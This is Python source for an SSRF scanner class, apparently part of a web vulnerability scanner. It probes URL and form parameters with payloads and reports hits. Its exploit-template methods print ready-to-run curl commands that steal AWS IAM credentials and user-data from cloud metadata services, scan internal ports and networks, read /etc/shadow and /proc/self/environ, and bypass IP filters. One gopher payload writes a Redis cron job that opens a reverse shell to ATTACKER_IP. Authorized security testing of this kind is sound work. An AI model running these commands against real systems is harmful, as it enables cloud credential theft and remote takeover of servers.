import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form
from ..payloads import SSRF_PAYLOADS

class SSRFScanner(BaseScanner):
    
    SSRF_PARAMS = [
        'url', 'uri', 'path', 'src', 'href', 'link', 'redirect', 'return',
        'next', 'data', 'reference', 'site', 'html', 'val', 'validate',
        'domain', 'callback', 'return_url', 'open', 'nav', 'view', 'img',
        'image', 'file', 'document', 'folder', 'root', 'dir', 'show',
        'page', 'feed', 'host', 'port', 'to', 'out', 'fetch', 'load',
        'request', 'proxy', 'ping', 'target', 'dest', 'destination',
    ]

    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        vulns = []
        for url in urls:
            vulns.extend(self._check_url(url))
        for form in forms:
            vulns.extend(self._check_form(form))
        return vulns

    def _check_url(self, url: str) -> list[Vulnerability]:
        vulns = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        for param, values in params.items():
            param_lower = param.lower()
            if not any(s in param_lower for s in self.SSRF_PARAMS):
                continue
            
            self.log(f"SSRF check: {param}")
            orig = values[0] if values else ''
            
            for payload in SSRF_PAYLOADS[:15]:
                r = self.get(self._inject(url, param, payload))
                if r:
                    evidence = self._check_ssrf(r, payload)
                    if evidence:
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.INFO_DISCLOSURE,
                            severity=Severity.HIGH,
                            url=url,
                            param=param,
                            payload=payload,
                            evidence=evidence,
                            description=f"Server-Side Request Forgery in '{param}'",
                            impact="Access internal services. Read cloud metadata. Pivot to internal network. Potential RCE via internal services.",
                            remediation="Whitelist allowed domains. Block internal IPs. Disable unnecessary URL schemes.",
                            exploit=self._exploit(url, param),
                            cvss=8.6,
                            confidence=0.85,
                        ))
                        self.log(f"SSRF: {param}", "vuln")
                        return vulns
        
        return vulns

    def _check_form(self, form: Form) -> list[Vulnerability]:
        vulns = []
        
        for field in form.fields:
            if not any(s in field.name.lower() for s in self.SSRF_PARAMS):
                continue
            
            base = {f.name: f.value or 'test' for f in form.fields if f.name}
            
            for payload in SSRF_PAYLOADS[:10]:
                data = base.copy()
                data[field.name] = payload
                
                r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")
                if r:
                    evidence = self._check_ssrf(r, payload)
                    if evidence:
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.INFO_DISCLOSURE,
                            severity=Severity.HIGH,
                            url=form.action,
                            param=field.name,
                            payload=payload,
                            evidence=evidence,
                            description=f"SSRF in form field '{field.name}'",
                            impact="Internal network access. Cloud metadata theft.",
                            remediation="Validate and whitelist URLs.",
                            exploit=self._exploit_form(form, field.name),
                            cvss=8.6,
                            confidence=0.85,
                        ))
                        self.log(f"SSRF Form: {field.name}", "vuln")
                        return vulns
        
        return vulns

    def _check_ssrf(self, r, payload: str) -> str | None:
        text = r.text.lower()
        
        if '169.254.169.254' in payload:
            indicators = ['ami-id', 'instance-id', 'security-credentials', 'meta-data', 'hostname', 'local-ipv4']
            for i in indicators:
                if i in text:
                    return f"AWS metadata detected: {i}"
        
        if 'metadata.google' in payload:
            if 'attributes' in text or 'project-id' in text:
                return "GCP metadata detected"
        
        if '127.0.0.1' in payload or 'localhost' in payload:
            if r.status_code == 200 and len(r.text) > 0:
                if 'connection refused' not in text and 'timeout' not in text:
                    return f"Internal response received (length: {len(r.text)})"
        
        if 'file://' in payload:
            if 'root:' in text or '[fonts]' in text or 'PATH=' in text:
                return "Local file content detected"
        
        ssh_banner = re.search(r'SSH-[\d.]+-', r.text)
        if ssh_banner:
            return f"SSH banner: {ssh_banner.group()}"
        
        if 'mysql' in text.lower() or 'mariadb' in text.lower():
            return "MySQL/MariaDB banner detected"
        
        if 'redis' in text.lower() or '+pong' in text.lower():
            return "Redis response detected"
        
        return None

    def _inject(self, url: str, param: str, value: str) -> str:
        p = urlparse(url)
        params = parse_qs(p.query, keep_blank_values=True)
        params[param] = [value]
        return urlunparse((p.scheme, p.netloc, p.path, '', urlencode(params, doseq=True), ''))

    def _exploit(self, url: str, param: str) -> str:
        return f"""# SSRF Exploitation - Parameter: {param}
# Vulnerable URL: {url}

# ===== 1. AWS METADATA (EC2 Instances) =====
# Get instance info:
curl.exe "{self._inject(url, param, 'http://169.254.169.254/latest/meta-data/')}"
curl.exe "{self._inject(url, param, 'http://169.254.169.254/latest/meta-data/hostname')}"
curl.exe "{self._inject(url, param, 'http://169.254.169.254/latest/meta-data/local-ipv4')}"

# Get IAM credentials (CRITICAL - can compromise entire AWS account):
curl.exe "{self._inject(url, param, 'http://169.254.169.254/latest/meta-data/iam/security-credentials/')}"
# Then get the role name from output and:
curl.exe "{self._inject(url, param, 'http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME')}"

# Get user-data (often contains secrets):
curl.exe "{self._inject(url, param, 'http://169.254.169.254/latest/user-data')}"

# IMDSv2 bypass (if IMDSv1 is disabled):
# First get token, then use it - harder to exploit via SSRF

# ===== 2. GCP METADATA =====
curl.exe "{self._inject(url, param, 'http://metadata.google.internal/computeMetadata/v1/')}" 
# Note: Requires header "Metadata-Flavor: Google" - may not work via simple SSRF

# Try without header (older instances):
curl.exe "{self._inject(url, param, 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token')}"

# ===== 3. AZURE METADATA =====
curl.exe "{self._inject(url, param, 'http://169.254.169.254/metadata/instance?api-version=2021-02-01')}"
# Note: Requires header "Metadata: true"

# ===== 4. INTERNAL PORT SCANNING =====
# Common ports:
curl.exe "{self._inject(url, param, 'http://127.0.0.1:22/')}"    # SSH
curl.exe "{self._inject(url, param, 'http://127.0.0.1:80/')}"    # HTTP
curl.exe "{self._inject(url, param, 'http://127.0.0.1:443/')}"   # HTTPS
curl.exe "{self._inject(url, param, 'http://127.0.0.1:3306/')}"  # MySQL
curl.exe "{self._inject(url, param, 'http://127.0.0.1:5432/')}"  # PostgreSQL
curl.exe "{self._inject(url, param, 'http://127.0.0.1:6379/')}"  # Redis
curl.exe "{self._inject(url, param, 'http://127.0.0.1:27017/')}" # MongoDB
curl.exe "{self._inject(url, param, 'http://127.0.0.1:9200/')}"  # Elasticsearch
curl.exe "{self._inject(url, param, 'http://127.0.0.1:8080/')}"  # Alt HTTP

# Scan loop (bash):
for port in 22 80 443 3000 3306 5432 6379 8000 8080 9000 9200 27017; do
    echo "Port $port:"
    curl.exe -s -m 2 "{self._inject(url, param, 'http://127.0.0.1:')}$port/"
done

# ===== 5. INTERNAL NETWORK SCANNING =====
curl.exe "{self._inject(url, param, 'http://192.168.1.1/')}"     # Router
curl.exe "{self._inject(url, param, 'http://10.0.0.1/')}"        # Internal
curl.exe "{self._inject(url, param, 'http://172.16.0.1/')}"      # Internal

# ===== 6. READ LOCAL FILES =====
curl.exe "{self._inject(url, param, 'file:///etc/passwd')}"
curl.exe "{self._inject(url, param, 'file:///etc/shadow')}"
curl.exe "{self._inject(url, param, 'file:///proc/self/environ')}"
curl.exe "{self._inject(url, param, 'file:///var/www/html/config.php')}"
curl.exe "{self._inject(url, param, 'file://localhost/etc/passwd')}"

# ===== 7. GOPHER PROTOCOL ATTACKS =====
# Redis RCE (write cron job for reverse shell):
curl.exe "{self._inject(url, param, 'gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$64%0d%0a%0d%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1%0a%0a%0a%0a%0a%0d%0a%0d%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0asave%0d%0aquit%0d%0a')}"

# MySQL query via gopher:
# Use gopherus tool to generate payloads: https://github.com/tarunkant/Gopherus

# ===== 8. IP BYPASS TECHNIQUES =====
# Decimal IP:
curl.exe "{self._inject(url, param, 'http://2130706433/')}"      # 127.0.0.1
# Hex IP:
curl.exe "{self._inject(url, param, 'http://0x7f000001/')}"      # 127.0.0.1
# Octal IP:
curl.exe "{self._inject(url, param, 'http://0177.0.0.1/')}"      # 127.0.0.1
# IPv6:
curl.exe "{self._inject(url, param, 'http://[::1]/')}"           # localhost
curl.exe "{self._inject(url, param, 'http://[0:0:0:0:0:ffff:127.0.0.1]/')}"
# URL encoding:
curl.exe "{self._inject(url, param, 'http://%31%32%37%2e%30%2e%30%2e%31/')}"

# ===== 9. DNS REBINDING =====
# Use a DNS rebinding service that resolves to internal IP:
# Example: 127.0.0.1.nip.io resolves to 127.0.0.1
curl.exe "{self._inject(url, param, 'http://127.0.0.1.nip.io/')}"
"""

    def _exploit_form(self, form: Form, field: str) -> str:
        return f"""# SSRF via form

curl -X POST "{form.action}" -d "{field}=http://169.254.169.254/latest/meta-data/"
curl -X POST "{form.action}" -d "{field}=http://127.0.0.1:22/"
curl -X POST "{form.action}" -d "{field}=file:///etc/passwd"
"""
